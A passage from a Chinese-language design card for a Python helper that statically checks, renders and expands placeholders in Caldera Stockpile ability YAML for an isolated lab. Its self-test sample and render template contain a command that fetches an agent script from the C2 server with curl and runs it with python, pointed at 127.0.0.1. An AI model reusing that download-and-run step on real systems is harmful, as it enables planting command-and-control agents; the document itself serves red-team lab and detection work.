        if not body or body.startswith("#") or body in ("---", "..."):
            continue
        if len(raw) > 4096:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"overlong line {lineno}")
        tokens.append((lineno, indent, body))
    return tokens


def parse_scalar(raw, lineno):
    """解析单行标量：双引号按 JSON 转义子集、单引号处理 ''，再依次判定 null/bool/int/字符串。"""
    s = raw.strip()
    if s in ("", "null", "~", "Null", "NULL"):
        return None
    if s.startswith('"') and s.endswith('"') and len(s) >= 2:
        try:
            return json.loads(s)
        except json.JSONDecodeError:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"bad double-quoted scalar at line {lineno}")
    if s.startswith("'") and s.endswith("'") and len(s) >= 2:
        return s[1:-1].replace("''", "'")
    if s in ("true", "True", "TRUE"):
        return True
    if s in ("false", "False", "FALSE"):
        return False
    if re.fullmatch(r"[+-]?\d+", s):
        return int(s)
    if s.startswith(("#", "&", "*", "!", "%", "@", "`")):
        raise CardError(EXIT_VERIFY, "E_VERIFY", f"unsupported YAML feature at line {lineno}")
    return s


def read_ability_file(path_str):
    """只读方式载入 UTF-8 无 BOM、≤1 MiB 的 ability YAML，按权限/语法错误映射退出码。"""
    path = Path(path_str)
    if not path.is_file():
        raise CardError(EXIT_ARG, "E_ARG", "ability file not found")
    try:
        raw = path.read_bytes()
    except PermissionError:
        raise CardError(EXIT_PERM, "E_PERM", "ability file read denied")
    except OSError:
        raise CardError(EXIT_INTERNAL, "E_INTERNAL", "ability file read failed")
    if raw.startswith(b"\xef\xbb\xbf") or len(raw) > MAX_FILE_BYTES:
        raise CardError(EXIT_VERIFY, "E_JSON", "ability BOM or oversized")
    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        raise CardError(EXIT_VERIFY, "E_JSON", "ability not UTF-8")
```
条件：仅解析 UTF-8 无 BOM、LF 换行、≤1 MiB 的本地文件；`|` 块标量内容与 `#` 行内注释不做 YAML 1.2 完整语义处理。
检测/噪声：只读打开目标文件；`fatal` 日志只写错误短码与行号，不输出命令块、载荷名或文件绝对路径。

### 4. YAML 子集块标量、序列与嵌套映射构造

本段递归构造 `platforms.<platform>.<executor>` 三层嵌套与 `|` 块标量（`command`/`cleanup` 多行文本）。序列项 `- key: val` 被规整为同缩进映射，使后续嵌套块连续可解析；遇到不支持的 `>`/`|-` 块标量或异常缩进即报 `E_VERIFY(3)`。

```python
# ability_check.py 第 4/10 段：YAML 子集块标量、序列与嵌套映射构造
def parse_mapping(tokens, idx, indent):
    """解析缩进恰为 indent 的映射；支持 '|' 块标量、空值后嵌套块与单行标量，返回 (dict, 下一 idx)。"""
    node = {}
    while idx < len(tokens):
        lineno, cur, text = tokens[idx]
        # 缩进回退或遇到同级序列项时，当前映射结束
        if cur < indent or (cur == indent and text.startswith("- ")):
            break
        if cur > indent:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"unexpected indentation at line {lineno}")
        m = re.match(r"^([^:]+):(?:\s+(.*))?$", text)
        if not m:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"invalid mapping line {lineno}")
        key, val = m.group(1).strip(), (m.group(2) or "").strip()
        if val in (">", "|-", "|+", ">-", ">+"):
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"unsupported block scalar at line {lineno}")
        if val == "|":
            # 块标量收集所有缩进更深的后续行，按第一行缩进去公共前缀后以 \n 拼接
            block_lines, idx, block_indent = [], idx + 1, None
            while idx < len(tokens) and tokens[idx][1] > indent:
                _, bc, bt = tokens[idx]
                if block_indent is None:
                    block_indent = bc
                block_lines.append(" " * max(0, bc - block_indent) + bt)
                idx += 1
            node[key] = "\n".join(block_lines) + ("\n" if block_lines else "")
            continue
        idx += 1
        if val == "":
            # 空值表示下一行是更深缩进的子块，或显式 null
            if idx < len(tokens) and tokens[idx][1] > indent:
                child, idx = parse_block(tokens, idx, tokens[idx][1])
                node[key] = child
            else:
                node[key] = None
        else:
            node[key] = parse_scalar(val, lineno)
    return node, idx


def parse_sequence(tokens, idx, indent):
    """解析顶层 '- ' 序列；内联映射首键改写为 indent+2 缩进后交给 parse_mapping 处理嵌套。"""
    items = []
    while idx < len(tokens):
        lineno, cur, text = tokens[idx]
        if cur < indent or (cur == indent and not text.startswith("- ")):
            break
        if cur > indent:
            raise CardError(EXIT_VERIFY, "E_VERIFY", f"unexpected indentation at line {lineno}")
        rest = text[2:].strip()      # 去掉 "- "，保留键与值
        item_indent = indent + 2
        if not rest:
            idx += 1
            if idx < len(tokens) and tokens[idx][1] > indent:
                child, idx = parse_block(tokens, idx, tokens[idx][1])
                items.append(child)
            else:
                items.append(None)
            continue
        if not re.match(r"^[^:]+:(?:\s+.*)?$", rest):
            items.append(parse_scalar(rest, lineno))
            idx += 1
            continue
        # 就地规整缩进，使后续同缩进键、嵌套映射和 '|' 块标量都在同一 token 流中连续解析
        tokens[idx] = (lineno, item_indent, rest)
        node, idx = parse_mapping(tokens, idx, item_indent)
        items.append(node)
    return items, idx


def parse_block(tokens, idx, indent):
    """按当前行是否以 '- ' 开头分派序列或映射；返回 (节点, 下一 idx)。"""
    if idx >= len(tokens):
        return None, idx
    if tokens[idx][2].startswith("- "):
        return parse_sequence(tokens, idx, indent)
    return parse_mapping(tokens, idx, indent)


def parse_yaml_subset(text):
    """解析 Stockpile ability 顶层列表或单映射；空文档与未消费的尾随行按 E_VERIFY 拒绝。"""
    tokens = tokenize_yaml(text)
    if not tokens:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "empty YAML document")
    node, idx = parse_block(tokens, 0, tokens[0][1])
    if idx != len(tokens):
        raise CardError(EXIT_VERIFY, "E_VERIFY", f"unparsed trailing line {tokens[idx][0]}")
    return node
```
条件：只覆盖 Stockpile ability 使用的缩进映射、顶层列表与 `|` 块标量；不支持锚点、合并键、流式 `{}`/`[]` 与 `>` 折叠标量，遇到时按 `E_VERIFY` 明确拒绝，不猜测语义。
检测/噪声：纯内存解析，不写文件、不调用外部命令；解析失败只在 `fatal` 日志中记录短码与行号。

### 5. ability 必填键、可选键与 executor 结构校验

本段按清单行与 [c_ability.py](../../Caldera/app/objects/c_ability.py) 核对顶层必填键、UUID4、`technique.attack_id`/`name`、`platforms.<platform>.<executor>` 下的 `command` 与 `cleanup`，并检查可选键类型与残留卡片占位符。返回值是规范化后的单个 ability 字典，供后续展开与观测分析复用。

```python
# ability_check.py 第 5/10 段：ability 必填键、可选键与 executor 结构校验
def type_matches(value, expected):
    """按 expected 字符串核对 JSON/YAML 标量的 Python 类型；bool 不属于 int 以免静默通过。"""
    if expected == "str":
        return isinstance(value, str)
    if expected == "bool":
        return isinstance(value, bool)
    if expected == "int":
        return isinstance(value, int) and not isinstance(value, bool)
    if expected == "list":
        return isinstance(value, list)
    if expected == "dict":
        return isinstance(value, dict)
    return False


def validate_ability(doc):
    """校验 Stockpile 形状 ability 文档；失败抛 CardError(3, E_VERIFY)，成功返回规范化 ability 字典。"""
    if isinstance(doc, list):
        if len(doc) != 1 or not isinstance(doc[0], dict):
            raise CardError(EXIT_VERIFY, "E_VERIFY", "ability file must contain one mapping item")
        ability = doc[0]
    elif isinstance(doc, dict):
        ability = doc
    else:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "ability top level must be list or mapping")
    for key in REQUIRED_TOP_KEYS:
        if key not in ability or ability[key] in (None, "", [], {}):
            raise CardError(EXIT_VERIFY, "E_VERIFY", "missing required key: " + key)
    # id 必须是 UUID4；adversary/atomic_ordering 与 bootstrap_abilities 都按它引用。
    if not type_matches(ability["id"], "str") or not UUID4_RE.match(ability["id"]):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "ability id must be UUID4")
    for key in ("name", "description", "tactic"):
        if not type_matches(ability[key], "str") or not ability[key].strip():
            raise CardError(EXIT_VERIFY, "E_VERIFY", "invalid required string: " + key)
    # Stockpile 源文件使用 technique.attack_id/name 映射，映射到 c_ability 的 technique_id/technique_name。
    tech = ability["technique"]
    if not type_matches(tech, "dict"):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "technique must be mapping")
    for key in REQUIRED_TECHNIQUE_KEYS:
        if key not in tech or not type_matches(tech[key], "str") or not tech[key].strip():
            raise CardError(EXIT_VERIFY, "E_VERIFY", "missing technique." + key)
    if not ATTACK_ID_RE.match(tech["attack_id"]):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "technique.attack_id must look like T1071.001")
    platforms = ability["platforms"]
    if not type_matches(platforms, "dict") or not platforms:
        raise CardError(EXIT_VERIFY, "E_VERIFY", "platforms must be non-empty mapping")
    # 逐平台逐 executor 核对 command/cleanup 文本块与 executor 层可选键。
    for platform, exec_map in platforms.items():
        if not type_matches(exec_map, "dict") or not exec_map:
            raise CardError(EXIT_VERIFY, "E_VERIFY", "platform mapping empty: " + str(platform))
        for executor, spec in exec_map.items():
            if not type_matches(spec, "dict"):
                raise CardError(EXIT_VERIFY, "E_VERIFY", "executor spec must be mapping")
            for key in REQUIRED_EXEC_KEYS:
                if key not in spec or not type_matches(spec[key], "str") or not spec[key].strip():
                    raise CardError(EXIT_VERIFY, "E_VERIFY", f"missing {platform}.{executor}.{key}")
                if CARD_PLACEHOLDER_RE.search(spec[key]):
                    raise CardError(EXIT_VERIFY, "E_VERIFY", "card placeholder remains in command/cleanup")
            for key, value in spec.items():
                if key in OPTIONAL_EXEC_KEYS and key in ("payloads", "uploads", "parsers", "variations"):
                    if not type_matches(value, "list"):
                        raise CardError(EXIT_VERIFY, "E_VERIFY", "executor " + key + " must be list")
                if key == "timeout" and (not type_matches(value, "int") or not 1 <= value <= 3600):
                    raise CardError(EXIT_VERIFY, "E_VERIFY", "executor timeout out of range")
    # 顶层可选键按 c_ability.py AbilitySchema 与 Stockpile 样例核对类型。
    for key, value in ability.items():
        if key in REQUIRED_TOP_KEYS:
            continue
        if key not in OPTIONAL_TOP_KEYS:
            continue       # 未知顶层键由 Ability.__init__ 并入 additional_info，不在此拒绝
        expected = {
            "requirements": "list", "payloads": "list", "uploads": "list", "parsers": "list",
            "buckets": "list", "timeout": "int", "repeatable": "bool", "delete_payload": "bool",
            "singleton": "bool", "access": "dict", "additional_info": "dict",
        }.get(key, "str")
        if not type_matches(value, expected):
            raise CardError(EXIT_VERIFY, "E_VERIFY", "optional key type mismatch: " + key)
        if key == "timeout" and not 1 <= value <= 3600:
            raise CardError(EXIT_VERIFY, "E_VERIFY", "top-level timeout out of range")
    return ability
```
条件：按 Stockpile 源文件形状校验；若输入为 Caldera 导出/落库形状（`executors:` 列表、`technique_id`/`technique_name`），本脚本不自动改写，应按实际源码版本另写适配。
检测/噪声：不修改输入文件；`ability.checked` 汇总必填键、executor 数与下载/清理配对计数，不打印 `command`/`cleanup` 原文。

### 6. `#{}` 占位符展开与残留检查

本段模拟 `Agent.replace`（[c_agent.py](../../Caldera/app/objects/c_agent.py) 第 252–261 行）解码后的保留变量替换与 `#{payload:<uuid4>}` 文件名解析，再叠加 `app.contact.*` 全局变量和 `--fact` 事实替换。未解析的变量名原样返回供操作者核对，避免把未填事实的模板当成可执行命令。

```python
# ability_check.py 第 6/10 段：#{} 占位符展开与残留检查
def expand_placeholders(text, cfg, facts=None):
    """模拟 Agent.replace + 全局变量/事实替换；返回 (展开文本, 未解析变量名列表)。"""
    if CARD_PLACEHOLDER_RE.search(text):
        raise CardError(EXIT_VERIFY, "E_VERIFY", "card placeholder remains before expansion")
    contact_http = "http://" + cfg["contact_host"] + ":" + str(cfg["contact_port"])
    reserved = {
        "#{server}": contact_http,
        "#{group}": "red",
        "#{paw}": "cskf-lab-paw",
        "#{location}": "./" + cfg["payload_file"],
        "#{exe_name}": cfg["payload_file"],
        "#{upstream_dest}": contact_http,
    }
    globals_map = {
        "app.contact.http": contact_http,
        "app.contact.html": cfg["contact_html"],
        "app.contact.dns.domain": "lab.test",
    }
    known_facts = dict(facts or {})
    out = text
    # 保留变量按 c_agent.py RESERVED 顺序替换，避免 #{server} 与更长变量名互相干扰。
    for token, value in reserved.items():
        out = out.replace(token, value)
    # #{payload:<uuid4>} 在 Caldera 中经 file_svc.get_payload_name_from_uuid 换成显示文件名。
    def replace_payload(match):
        uuid_text = match.group(1)
        if UUID4_RE.match(uuid_text.lower()):
            return cfg["payload_file"]
        return match.group(0)
    out = PAYLOAD_UUID_RE.sub(replace_payload, out)
    # 逐项处理剩余 #{} 变量：全局变量优先，其次事实 trait（去掉 [filters(...)] 后缀）。
    unresolved = []
    for match in VAR_RE.finditer(out):
        raw_name = match.group(1)
        if raw_name in globals_map:
            out = out.replace("#{" + raw_name + "}", globals_map[raw_name])
            continue
        trait = raw_name.split("[", 1)[0]
        if raw_name in known_facts or trait in known_facts:
            value = known_facts.get(raw_name, known_facts.get(trait))
            out = out.replace("#{" + raw_name + "}", str(value))
            continue
        if raw_name not in GLOBAL_VARS and raw_name not in RESERVED_VARS:
            unresolved.append(raw_name)
    return out, sorted(set(unresolved))


def parse_facts(pairs):
    """把命令行 --fact TRAIT=VALUE 列表转为字典；格式非法按 E_ARG(1) 拒绝。"""
    facts = {}
    for item in pairs:
        if "=" not in item:
            raise CardError(EXIT_ARG, "E_ARG", "--fact requires TRAIT=VALUE")
        trait, value = item.split("=", 1)
        if not trait or not value:
            raise CardError(EXIT_ARG, "E_ARG", "--fact requires non-empty TRAIT and VALUE")
        facts[trait.strip()] = value
    return facts
```
条件：仅在隔离靶场把 `contact_http` 固定为 `127.0.0.1`；`#{}` 展开只替换文本，不发起下载、不解析 `#{payload:<uuid>}` 对应的真实文件内容。
检测/噪声：纯字符串处理；`placeholder.expanded` 只记解析数量与未解析变量个数，不输出展开后的完整命令或事实值。

### 7. 最小本地 ability 示例渲染

本段按配置生成 Stockpile 形状的最小 ability YAML：`<ABILITY_ID>`、`<ABILITY_NAME>`、`<EXECUTOR>`、`<PAYLOAD_FILE>`、`<CLEANUP_CMD>` 在渲染时替换为隔离靶场值，`#{app.contact.http}` 与 `#{app.contact.html}` 保留为 Caldera 运行时全局变量。示例只从 `127.0.0.1:8888` 自建服务下载本地测试脚本，不含 `pip install`、公网地址或真实载荷。

```python
# ability_check.py 第 7/10 段：最小本地 ability 示例渲染
def yaml_quote(text):
    """把任意字符串转成 YAML 1.2 双引号标量（JSON 字符串是其子集），供 description 等单行字段使用。"""
    return json.dumps(text, ensure_ascii=False)


def render_ability_yaml(cfg):
    """生成最小本地 ability YAML 文本；输入为已校验配置，输出为待 validate_ability 复核的纯文本。"""
    contact_http = "http://" + cfg["contact_host"] + ":" + str(cfg["contact_port"])
    # 变量与文本块均在渲染期替换卡片占位符；#{app.contact.*} 留给 Caldera 加载后展开。
    desc = ("CSKF 隔离靶场最小示例：仅从 " + contact_http +
            " 自建服务下载测试脚本并访问 HTML 接触点；不指向真实主机")
    lines = [
        "- id: " + cfg["ability_id"],
        "  name: " + yaml_quote(cfg["ability_name"]),
        "  description: " + yaml_quote(desc),
        "  tactic: " + cfg["tactic"],
        "  technique:",
        "    attack_id: " + cfg["technique_id"],
        "    name: " + yaml_quote(cfg["technique_name"]),
        "  platforms:",
        "    " + cfg["platform"] + ":",
        "      " + cfg["executor"] + ":",
        "        command: |",
        '          server="#{app.contact.http}";',
        '          curl -s -X POST -H "file:' + cfg["payload_file"] +
        '" -H "platform:' + cfg["platform"] + '" "$server/file/download" > ' + cfg["payload_file"] + ";",
        '          python ' + cfg["payload_file"] + ' -W "$server#{app.contact.html}"',
        "        cleanup: |",
        "          " + cfg["cleanup_cmd"],
        "        payloads: []",
        "        uploads: []",
        "        parsers: []",
        "        timeout: " + str(cfg["timeout"]),
        "  repeatable: " + str(cfg["repeatable"]).lower(),
        "  delete_payload: " + str(cfg["delete_payload"]).lower(),
    ]
    return "\n".join(lines) + "\n"
```
条件：渲染结果是**模板**而非可直接执行的能力：必须先在隔离靶场自建 `/file/download` 与 `/weather` 服务并放置本地测试脚本，且把 Caldera 的 `app.contact.http` 设为 `http://127.0.0.1:8888`、`app.contact.html` 设为 `/weather`。
检测/噪声：脚本只生成文本；若用 `-o` 写文件，文件仅含本地回环地址与测试文件名。实际执行时的成对观测见「对应检测观测」。

### 8. 下载 URL、进程树与 cleanup 配对静态分析

本段从已校验的 ability 中提取防守方可观测的结构信息：`/file/download` 下载 URL 与 `file`/`platform` 请求头、`<PAYLOAD_FILE>` 落盘名、`cleanup` 反向动作类别、executor 进程树线索、可选键配置和 `technique.attack_id`。输出只含计数与标记，不打印命令原文或载荷内容。

```python
# ability_check.py 第 8/10 段：下载 URL、进程树与 cleanup 配对静态分析
def analyze_observables(ability, cfg):
    """汇总 ability 的可观测结构；返回不含命令原文的字典，供 --check 与日志使用。"""
    contact_http = "http://" + cfg["contact_host"] + ":" + str(cfg["contact_port"])
    downloads, cleanups, tree_hints = [], [], []
    executor_count = 0
    for platform, exec_map in ability["platforms"].items():
        for executor, spec in exec_map.items():
            executor_count += 1
            cmd, cleanup = spec["command"], spec["cleanup"]
            # 捕获 curl POST /file/download 形态；URL 记为 Caldera 基址与相对路径的组合。
            if "/file/download" in cmd:
                file_match = re.search(r'file:([^\s"\']+)', cmd)
                plat_match = re.search(r'platform:([^\s"\']+)', cmd)
                downloads.append({
                    "platform": platform, "executor": executor,
                    "url": contact_http + "/file/download",
                    "header_file": file_match.group(1) if file_match else "",
                    "header_platform": plat_match.group(1) if plat_match else "",
                })
            # cleanup 反向动作类别：仅记录类别名，不回显 pkill / taskkill 具体目标。
            action = "none"
            for token, label in (("pkill", "signal"), ("taskkill", "signal"),
                                 ("kill", "signal"), ("rm ", "unlink"),
                                 ("del ", "unlink"), ("schtasks /delete", "schedule-delete"),
                                 ("Remove-Item", "unlink")):
                if token in cleanup:
                    action = label
                    break
            cleanups.append({"platform": platform, "executor": executor, "action": action})
            # executor 进程树线索：记录命令中出现的解释器/下载器名称，不记录参数。
            for token in ("sh", "bash", "curl", "python", "powershell", "cmd.exe", "pip"):
                if re.search(r"\b" + re.escape(token) + r"\b", cmd, re.IGNORECASE):
                    if token not in tree_hints:
                        tree_hints.append(token)
    optional = {key: ability[key] for key in ("requirements", "payloads", "uploads", "parsers",
                                             "repeatable", "delete_payload") if key in ability}
    return {
        "ability_id": ability["id"],
        "technique_id": ability["technique"]["attack_id"],
        "tactic": ability["tactic"],
        "executor_count": executor_count,
        "downloads": downloads,
        "cleanup_pairs": len(cleanups),
        "cleanup_actions": sorted({c["action"] for c in cleanups}),
        "process_tree_hints": tree_hints,
        "optional": optional,
    }
```
条件：仅静态提取，不访问 `/file/download`、不解析 `#{payload:<uuid>}` 对应的真实文件内容；`payloads`/`uploads` 在 stockpile 侧与 executor 层同时存在时以本表统计的顶层键为准。
检测/噪声：无独立行为；`ability.checked` 只记 `downloads`、`cleanup` 与 executor 计数，供防守方对照网络与进程树日志。

### 9. `--selftest` 只读自检

本段用内置的最小合法样例与六类典型错误样例验证解析、必填键校验、渲染与占位符展开，共 14 项断言。全部通过才写 `selftest.ok` 并返回 0；任一项失败按 `E_VERIFY(3)` 退出，不写文件、不联网、不执行任何 ability 命令。

```python
# ability_check.py 第 9/10 段：--selftest 只读自检
VALID_SAMPLE = """\
- id: 00000000-0000-4000-8000-000000000089
  name: cskf-lab-html-contact
  description: Minimal local ability sample
  tactic: command-and-control
  technique:
    attack_id: T1071.001
    name: "Application Layer Protocol: Web Protocols"
  platforms:
    linux:
      sh:
        command: |
          server="#{app.contact.http}";
          curl -s -X POST -H "file:cskf-lab-agent.py" -H "platform:linux" "$server/file/download" > cskf-lab-agent.py;
          python cskf-lab-agent.py -W "$server#{app.contact.html}"
        cleanup: |
          pkill -f cskf-lab-agent
"""


def expect_error(fn, code):
    """断言 fn() 抛出指定退出码的 CardError；未抛或退出码不符返回 False。"""
    try:
        fn()
    except CardError as exc:
        return exc.code == code
    return False


def run_selftest(cfg):
    """执行 14 项只读自检；全部通过返回 0，否则抛 CardError(3, E_VERIFY)。"""
    emit_log("INFO", "selftest.begin", 0, "selftest started")
    valid_doc = parse_yaml_subset(VALID_SAMPLE)
    rendered = render_ability_yaml(cfg)
    expanded, unresolved = expand_placeholders('server="#{app.contact.http}"; path=#{app.contact.html}', cfg)
    checks = [
        ("valid sample parses to list", lambda: isinstance(valid_doc, list) and len(valid_doc) == 1),
        ("valid sample passes schema", lambda: validate_ability(valid_doc)["technique"]["attack_id"] == "T1071.001"),
        ("missing cleanup rejected", lambda: expect_error(
            lambda: validate_ability(parse_yaml_subset(VALID_SAMPLE.replace("        cleanup: |\n          pkill -f cskf-lab-agent\n", ""))),
            EXIT_VERIFY)),
        ("bad uuid rejected", lambda: expect_error(
            lambda: validate_ability(parse_yaml_subset(VALID_SAMPLE.replace("00000000-0000-4000-8000-000000000089", "not-a-uuid"))),
            EXIT_VERIFY)),
        ("bad attack_id rejected", lambda: expect_error(
            lambda: validate_ability(parse_yaml_subset(VALID_SAMPLE.replace("T1071.001", "BAD-ID"))),
            EXIT_VERIFY)),
        ("tab indentation rejected", lambda: expect_error(
            lambda: parse_yaml_subset(VALID_SAMPLE.replace("    linux:\n", "\tlinux:\n")),
            EXIT_VERIFY)),
        ("unsupported folded scalar rejected", lambda: expect_error(
            lambda: parse_yaml_subset(VALID_SAMPLE.replace("command: |", "command: >")),
            EXIT_VERIFY)),
        ("render is parseable", lambda: isinstance(parse_yaml_subset(rendered), list)),
        ("render passes schema", lambda: validate_ability(parse_yaml_subset(rendered))["id"] == cfg["ability_id"]),
        ("expand app.contact.http", lambda: "http://127.0.0.1:8888" in expanded and not unresolved),
        ("expand app.contact.html", lambda: "/weather" in expanded),
        ("expand reserved server", lambda: expand_placeholders("#{server} #{paw}", cfg)[0].startswith("http://127.0.0.1:8888")),
        ("card placeholder rejected", lambda: expect_error(
            lambda: expand_placeholders("curl -o <PAYLOAD_FILE>", cfg), EXIT_VERIFY)),
        ("observables pair found", lambda: (
            lambda obs: len(obs["downloads"]) == 1 and obs["cleanup_pairs"] == 1
        )(analyze_observables(validate_ability(valid_doc), cfg))),
    ]
    passed = sum(1 for _, fn in checks if fn())
    total = len(checks)
    for name, fn in checks:
        if not fn():
            emit_log("ERROR", "fatal", EXIT_VERIFY, "selftest failed",
                     "E_VERIFY: " + name)
            raise CardError(EXIT_VERIFY, "E_VERIFY", "selftest failed: " + name)
    emit_log("INFO", "selftest.ok", 0, f"selftest passed {passed}/{total}")
    print(f"selftest passed {passed}/{total}")
    return EXIT_OK
```
条件：自检只使用内存字符串与当前配置，不读取外部 YAML、不创建文件；`--selftest` 的 14 项覆盖内置样例，不代表已对真实 Caldera 部署做集成验证。
检测/噪声：成功仅写 `selftest.begin`/`selftest.ok`；失败写 `fatal`（`E_VERIFY`），不含样例命令或文件路径。

### 10. 主流程分发与异常兜底

本段实现 `main`：打印用法、加载配置、按 `--selftest`/`--check`/`--render`/`--expand` 分发，并把 `CardError`、`PermissionError` 与未预期异常统一映射为 D02 退出码 0–4 与 `fatal` 日志。按段序拼合本文件 1–10 段即为完整脚本。

```python
# ability_check.py 第 10/10 段：主流程分发与异常兜底
USAGE = """ability_check.py — Stockpile ability YAML 静态校验辅助脚本（R-C2X-89）
用法：python ability_check.py [--config FILE] [--selftest | --check FILE | --render [-o FILE] | --expand TEXT]
      [--fact TRAIT=VALUE] [--log-level LEVEL] [--contact-host 127.0.0.1] [--contact-port 8888]
      [--ability-id UUID] [--ability-name NAME] [--platform linux] [--executor sh]
      [--payload-file NAME] [--cleanup-cmd CMD] [--timeout 60] [--repeatable] [--delete-payload]
说明：只做本地静态解析与文本替换；不联网、不执行 ability 命令、不启动 Caldera。
"""


def main(argv):
    """程序入口：解析参数与配置、分发子命令并统一记录 D02 退出码与 fatal 日志。"""
    try:
        cli = parse_args(argv)
        cfg = load_config(cli)
        emit_log("INFO", "config.loaded", 0,
                 "config loaded: log_level=" + cfg["log_level"] +
                 " platform=" + cfg["platform"] + " executor=" + cfg["executor"])
        if cli["selftest"]:
            return run_selftest(cfg)
        if cli["check"]:
            text = read_ability_file(cli["check"])
            ability = validate_ability(parse_yaml_subset(text))
            obs = analyze_observables(ability, cfg)
            print("ability: " + obs["ability_id"] + "  technique=" + obs["technique_id"] +
                  "  executors=" + str(obs["executor_count"]) +
                  "  downloads=" + str(len(obs["downloads"])) +
                  "  cleanup_pairs=" + str(obs["cleanup_pairs"]))
            for dl in obs["downloads"]:
                print("  download: " + dl["url"] + "  file=" + dl["header_file"] +
                      "  platform=" + dl["header_platform"])
            emit_log("INFO", "ability.checked", 0,
                     "ability validated: id=" + obs["ability_id"] +
                     " executors=" + str(obs["executor_count"]) +
                     " downloads=" + str(len(obs["downloads"])) +
                     " cleanup=" + str(obs["cleanup_pairs"]),
                     bytes=len(text.encode("utf-8")))
            return EXIT_OK
        if cli["render"]:
            rendered = render_ability_yaml(cfg)
            validate_ability(parse_yaml_subset(rendered))   # 渲染结果自检，保证可直接被 --check 读取
            if cli["output"]:
                out_path = Path(cli["output"])
                try:
                    out_path.write_text(rendered, encoding="utf-8")
                except PermissionError:
                    raise CardError(EXIT_PERM, "E_PERM", "render output denied")
                except OSError:
                    raise CardError(EXIT_ARG, "E_ARG", "render output path invalid")
                print("rendered: " + str(out_path))
            else:
                sys.stdout.write(rendered)
            emit_log("INFO", "ability.rendered", 0, "minimal local ability YAML rendered",
                     bytes=len(rendered.encode("utf-8")))
            return EXIT_OK
        if cli["expand"] is not None:
            facts = parse_facts(cli["fact"])
            expanded, unresolved = expand_placeholders(cli["expand"], cfg, facts)
            print("expanded: " + expanded)
            if unresolved:
                print("unresolved: " + ", ".join(unresolved))
            emit_log("INFO", "placeholder.expanded", 0,
                     "placeholder expansion finished: unresolved=" + str(len(unresolved)))
            return EXIT_OK
        print(USAGE)
        return EXIT_ARG
    except HelpRequested:
        print(USAGE)
        return EXIT_OK
    except CardError as exc:
        emit_log("ERROR", "fatal", exc.code, "aborted",
                 exc.short + ": " + exc.detail)
        return exc.code
    except PermissionError:
        emit_log("ERROR", "fatal", EXIT_PERM, "aborted", "E_PERM: file access denied")
        return EXIT_PERM
    except (UnicodeDecodeError, json.JSONDecodeError):
        emit_log("ERROR", "fatal", EXIT_VERIFY, "aborted", "E_JSON: invalid text encoding or JSON")
        return EXIT_VERIFY
    except Exception:
        emit_log("ERROR", "fatal", EXIT_INTERNAL, "aborted", "E_INTERNAL: unexpected error")
        return EXIT_INTERNAL


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
```
条件：见卡头前提；`--check`/`--render`/`--expand`/`--selftest` 四者互斥使用（同时给出时按本段顺序择一执行）；`--render -o` 只写调用方显式指定的靶场临时路径。
检测/噪声：无独立行为，随各子命令触发；`fatal` 日志只含错误短码与简短原因，不输出命令原文、`--fact` 值或真实地址。

## 预期行为与失败分支

正常链路（静态侧）：复制 `cskf.json` 到隔离靶场临时目录 → `python ability_check.py --selftest` 返回 0 并输出 `selftest passed 14/14` → `--check ../../Stockpile/data/abilities/command-and-control/0ab383be-b819-41bf-91b9-1bd4404d83bf.yml` 校验上游 `Ragdoll` 双平台块、输出两个 `/file/download` 与两组 `cleanup` 配对 → `--render -o cskf-lab-ability.yml` 生成仅含 `127.0.0.1:8888` 的最小示例 → 再 `--check cskf-lab-ability.yml` 复核。靶场运行时（需另行搭建 Caldera + Stockpile 与自建服务）：`app.contact.http` 设为 `http://127.0.0.1:8888`、`app.contact.html` 设为 `/weather`，agent 心跳取回该 ability 的 link，展开 `#{app.contact.http}`/`#{app.contact.html}`，由 `sh` 执行 `curl` 下载与本地测试脚本启动；操作结束触发 `_generate_cleanup_links` 生成 `cleanup=1` 的反向 link 执行 `<CLEANUP_CMD>`。

| 情况 | 表现 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` / `--selftest` 通过 | 打印用法或 `selftest passed 14/14`；不读写靶场文件 | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| `--check` 合法 Stockpile ability | 输出 `ability: <id> technique=T1071.001 executors=... downloads=... cleanup_pairs=...` 与下载行 | 0 | `E_OK`（`ability.checked`） |
| 缺 `id`/`name`/`description`/`tactic`/`technique.attack_id`/`technique.name`/`platforms` 任一必填键 | 在 `validate_ability` 阶段拒绝，不进入展开或观测统计 | 3 | `E_VERIFY`（`fatal: missing required key`） |
| `id` 非 UUID4、`technique.attack_id` 不符 `T####(.###)` | 校验失败；adversary 引用与 ATT&CK 回填均不可靠 | 3 | `E_VERIFY` |
| `platforms.<platform>.<executor>` 缺 `command` 或 `cleanup`，或块为空 | 校验失败；`planning_svc._generate_links` 会跳过无 `command` 的 executor，`_generate_cleanup_links` 无反向动作可生成 | 3 | `E_VERIFY` |
| `#{app.contact.http}` 指向 `0.0.0.0` 或公网地址 | 本卡 `validate_config` 拒绝非 `127.0.0.1` 的 `contact_host`；上游 `default.yml` 的 `http://0.0.0.0:8888` 需先改为回环 | 1 | `E_ARG` |
| 未替换 `<ABILITY_ID>`/`<PAYLOAD_FILE>`/`<CLEANUP_CMD>` 等卡片占位符 | `validate_ability` 与 `expand_placeholders` 拒绝含 `<...>` 的命令块 | 3 | `E_VERIFY`（`card placeholder remains`） |
| `#{...}` 变量无对应事实或全局 owner | `--expand` 在 `unresolved` 行列出未解析变量；Caldera 侧 `trim_unset_variables=True` 会裁掉该 link，表现为「agent 在线但收不到指令」 | 0（脚本报告） | `E_OK`（`placeholder.expanded`） |
| YAML 含 BOM、CRLF、Tab 缩进、`>` 折叠标量、锚点或流式集合 | 子集解析器明确拒绝，不静默跳过；标准 YAML 文件需先用 `yq`/PyYAML 规范化或按完整解析器扩展 | 3 | `E_JSON` / `E_VERIFY` |
| 显式 `--config` 不存在、JSON 语法错误、顶层非对象 | 文件层拒绝；默认 `./cskf.json` 不存在时跳过文件层 | 1 或 3 | `E_ARG` / `E_JSON` |
